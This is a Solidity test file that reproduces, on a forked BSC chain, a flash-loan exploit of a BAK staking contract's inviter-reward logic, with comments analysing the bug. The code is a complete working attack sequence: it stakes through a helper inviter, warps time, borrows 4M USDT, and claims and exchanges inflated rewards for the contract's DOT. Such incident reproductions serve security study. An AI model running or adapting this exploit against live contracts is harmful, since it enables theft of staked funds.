// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : 3,583.69 DOT (~1.8K USD; the staking contract held 3,583.99 DOT and was left with 0.30)
// Attacker : https://bscscan.com/address/0x4ec3392516bd59d4fd2f9e66f438ed65af824e2a
// Attack Contract : https://bscscan.com/address/0xd17adfabb2d253d043edeb1ea378b34185afe1f8 (flash borrower, the invitee)
//                   https://bscscan.com/address/0x1a02d6e753e4ac4c10f12a7846b0a4f3364778b6 (inviter, staked 1,000 USDT 6.1 days earlier)
// Vulnerable Contract : https://bscscan.com/address/0x8afed9008897420caceb0aa6d2bddcefd9cdcaa3
// Attack Tx : https://bscscan.com/tx/0xfc6553ded8889974e1eea73bf6e20e973b9cdc77e31950855f22fecd6c92ec0d

// @Info
// Vulnerable Contract Code : https://bscscan.com/address/0x8afed9008897420caceb0aa6d2bddcefd9cdcaa3#code (BAK staking, unverified, deployed 2023-04)
// Victim : the same staking contract (its DOT, the token of pool 6)

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133222450565615935
//
// The staking contract is unverified; what follows is what its calls, storage changes and fork runs show.
// A staker earns BAK at poolInfos(pid).rate per staked token per second since its last claim. An inviter that has at
// least two invitees is also paid on 10% of what its invitees have staked, and claimRewards() takes the invitees'
// stake as it is at the moment of the claim and multiplies it by the whole time since the inviter's last claim. Nothing
// is settled when an invitee deposits, binds or withdraws; a deposit by an invitee that is already bound only moves the
// inviter's last-claim time to now, so the borrowed deposit is made first and bound afterwards.
// The attacker staked 1,000 USDT from a helper contract (block 136799646) and had two EOAs bind it and stake 5 USDT
// each over the next 78 blocks. After 527,715 more seconds that position had earned 60 BAK. In the attack transaction a
// second contract flash-borrowed 4,000,000 USDT from a PancakeSwap V3 pool (fee 400 USDT), deposited it, called
// bindInviter(helper), the helper called claimRewards(0) and was paid 24,156.88 BAK, as if the 4,000,000 USDT had been
// staked under it for the whole 6.1 days, and the deposit was withdrawn in the same transaction. The helper then used
// the contract's own BAK-to-pool-token exchange (selector 0x57710894, fixed price list 0x427aff0d: 6.74 BAK per DOT)
// to turn 24,154.06 BAK into 3,583.69 DOT.
// No price is moved: the read that is wrong is a stake amount counted for time it was not staked.
// The attack needs an inviter whose last claim lies in the past: a deposit sets the depositor's last-claim time to
// block.timestamp, and an inviter without a stake of its own gets "Nothing to claim", so an inviter created in the
// attack transaction earns nothing. The attacker prepared it 6.1 days ahead. Here an Inviter contract takes the
// helper's place: it stakes 1,000 USDT and gets two 5 USDT invitees, and the 6.1 days are passed with one vm.warp (the
// wait is read from the attacker helper's recorded last-claim time, not typed in). The test contract buys the
// attacker's own 1,410 USDT (the stakes and the loan fee) with BNB on PancakeSwap and then plays the flash borrower
// with the same PancakeSwap V3 loan as the attack. The BAK exchanged is the attack's amount, so the DOT equals the
// attack's to the wei. The claim is 0.004 BAK smaller than the attack's: the helper's own 1,000 USDT earns from its
// deposit, 35 seconds before its second invitee's deposit moved its last-claim time, and the wait here is measured
// from the latter.
// testExploit: the full sequence.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IStaking {
    function deposit(uint256 amount, uint256 pid) external;
    function withdraw(uint256 amount, uint256 pid) external;
    function bindInviter(address inviter) external;
    function claimRewards(uint256 pid) external;
}

interface IPancakeV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IRouter {
    function getAmountsIn(uint256, address[] calldata) external view returns (uint256[] memory);
    function getAmountsOut(uint256, address[] calldata) external view returns (uint256[] memory);
    function swapETHForExactTokens(
        uint256 amountOut,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external payable returns (uint256[] memory);
}

// Plays the attacker's helper (0x1a02...): the inviter that staked days before the attack.
contract Inviter {
    function stake(IStaking staking, IERC20 usdt, uint256 amount) external {
        usdt.approve(address(staking), amount);
        staking.deposit(amount, 0);
    }

    function claimAndExchange(IStaking staking, IERC20 bak, IERC20 dot, uint256 pid, uint256 bakIn) external {
        staking.claimRewards(0);
        bak.approve(address(staking), bakIn);
        (bool ok,) = address(staking).call(abi.encodeWithSelector(0x57710894, pid, bakIn));
        require(ok, "BAK exchange failed");
        dot.transfer(msg.sender, dot.balanceOf(address(this)));
        bak.transfer(msg.sender, bak.balanceOf(address(this)));
    }
}

// One of the helper's two small invitees.
contract Invitee {
    function stake(IStaking staking, IERC20 usdt, address inviter, uint256 amount) external {
        usdt.approve(address(staking), amount);
        staking.deposit(amount, 0);
        staking.bindInviter(inviter);
    }
}

contract BAKStaking_exp is BaseTestWithBalanceLog {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant BAK = IERC20(0x14E3416860F3502E5DCb437f309D0B0F9011C181);
    IERC20 constant DOT = IERC20(0x7083609fCE4d1d8Dc0C979AAb8c869Ea2C873402);
    IStaking constant STAKING = IStaking(0x8afEd9008897420CaCeB0aa6d2BdDCEfD9CdCaa3);
    IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IPancakeV3Pool constant FLASH_POOL = IPancakeV3Pool(0x92b7807bF19b7DDdf89b706143896d05228f3121); // USDT/USDC 0.01%
    address constant ATTACK_HELPER = 0x1A02d6E753E4aC4c10f12A7846b0a4F3364778B6;
    uint256 constant USDT_POOL = 0;
    uint256 constant DOT_POOL = 6;
    uint256 constant OWN_STAKE = 1000 ether; // the helper's stake in the attack
    uint256 constant SMALL_STAKE = 5 ether; // each of the helper's two earlier invitees
    uint256 constant FLASH = 4_000_000 ether; // flash-borrowed in the attack
    uint256 constant FLASH_FEE = 400 ether; // 0.01% of the loan, as paid in the attack
    uint256 constant BAK_EXCHANGED = 24_154_060_619_827_726_288_606; // BAK the helper exchanged for DOT in the attack

    Inviter inviter;

    function setUp() public {
        vm.createSelectFork("bsc", 137_969_066 - 1);
        fundingToken = address(DOT);
        vm.label(address(USDT), "USDT");
        vm.label(address(BAK), "BAK");
        vm.label(address(DOT), "DOT");
        vm.label(address(STAKING), "BAK staking");
        vm.label(address(FLASH_POOL), "PancakeV3 USDT/USDC");
    }

    function testExploit() public balanceLog {
        uint256 stakingDot = DOT.balanceOf(address(STAKING));

        // 1. Earlier transactions: buy the attacker's own USDT, stake from the inviter, bind two small invitees, and
        //    wait as long as the attacker's helper did.
        uint256 wait = block.timestamp - lastClaimTime(ATTACK_HELPER);
        address[] memory path = new address[](2);
        (path[0], path[1]) = (address(WBNB), address(USDT));
        uint256 own = OWN_STAKE + 2 * SMALL_STAKE + FLASH_FEE;
        uint256 bnbIn = ROUTER.getAmountsIn(own, path)[0];
        ROUTER.swapETHForExactTokens{value: bnbIn}(own, path, address(this), block.timestamp);
        inviter = new Inviter();
        USDT.transfer(address(inviter), OWN_STAKE);
        inviter.stake(STAKING, USDT, OWN_STAKE);
        for (uint256 i; i < 2; i++) {
            Invitee small = new Invitee();
            USDT.transfer(address(small), SMALL_STAKE);
            small.stake(STAKING, USDT, address(inviter), SMALL_STAKE);
        }
        vm.warp(block.timestamp + wait);

        // 2. Attack transaction: a borrowed deposit is bound to the inviter only for the length of one claim.
        FLASH_POOL.flash(address(this), FLASH, 0, "");
        uint256 dot = DOT.balanceOf(address(this));
        uint256 bakLeft = BAK.balanceOf(address(this));

        address[] memory toUsdt = new address[](3);
        (toUsdt[0], toUsdt[1], toUsdt[2]) = (address(DOT), address(WBNB), address(USDT));
        uint256 usdtValue = ROUTER.getAmountsOut(dot, toUsdt)[2];

        emit log_named_decimal_uint("BNB spent on the attacker's own USDT (stakes + loan fee)", bnbIn, 18);
        emit log_named_uint("seconds between the stake and the claim", wait);
        emit log_named_decimal_uint("BAK paid by claimRewards", BAK_EXCHANGED + bakLeft, 18);
        emit log_named_decimal_uint("BAK left after the exchange", bakLeft, 18);
        emit log_named_decimal_uint("staking contract DOT before", stakingDot, 18);
        emit log_named_decimal_uint("staking contract DOT after", DOT.balanceOf(address(STAKING)), 18);
        emit log_named_decimal_uint("attacker DOT", dot, 18);
        emit log_named_decimal_uint("DOT sold on PancakeSwap V2 would give USDT", usdtValue, 18);
        emit log_named_decimal_int(
            "attacker net USDT after the flash loan fee", int256(usdtValue) - int256(FLASH_FEE), 18
        );

        assertGt(dot, DOT.balanceOf(address(STAKING)) * 100); // the contract is left with under 1% of its DOT
        assertGt(usdtValue, FLASH_FEE);
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        require(msg.sender == address(FLASH_POOL), "not the pool");
        USDT.approve(address(STAKING), FLASH);
        STAKING.deposit(FLASH, USDT_POOL);
        STAKING.bindInviter(address(inviter));
        inviter.claimAndExchange(STAKING, BAK, DOT, DOT_POOL, BAK_EXCHANGED);
        STAKING.withdraw(FLASH, USDT_POOL);
        USDT.transfer(address(FLASH_POOL), FLASH + fee0);
    }

    function lastClaimTime(address account) internal view returns (uint256) {
        (bool ok, bytes memory ret) =
            address(STAKING).staticcall(abi.encodeWithSelector(0x8cdc0cf6, USDT_POOL, account));
        require(ok);
        return abi.decode(ret, (uint256));
    }
}
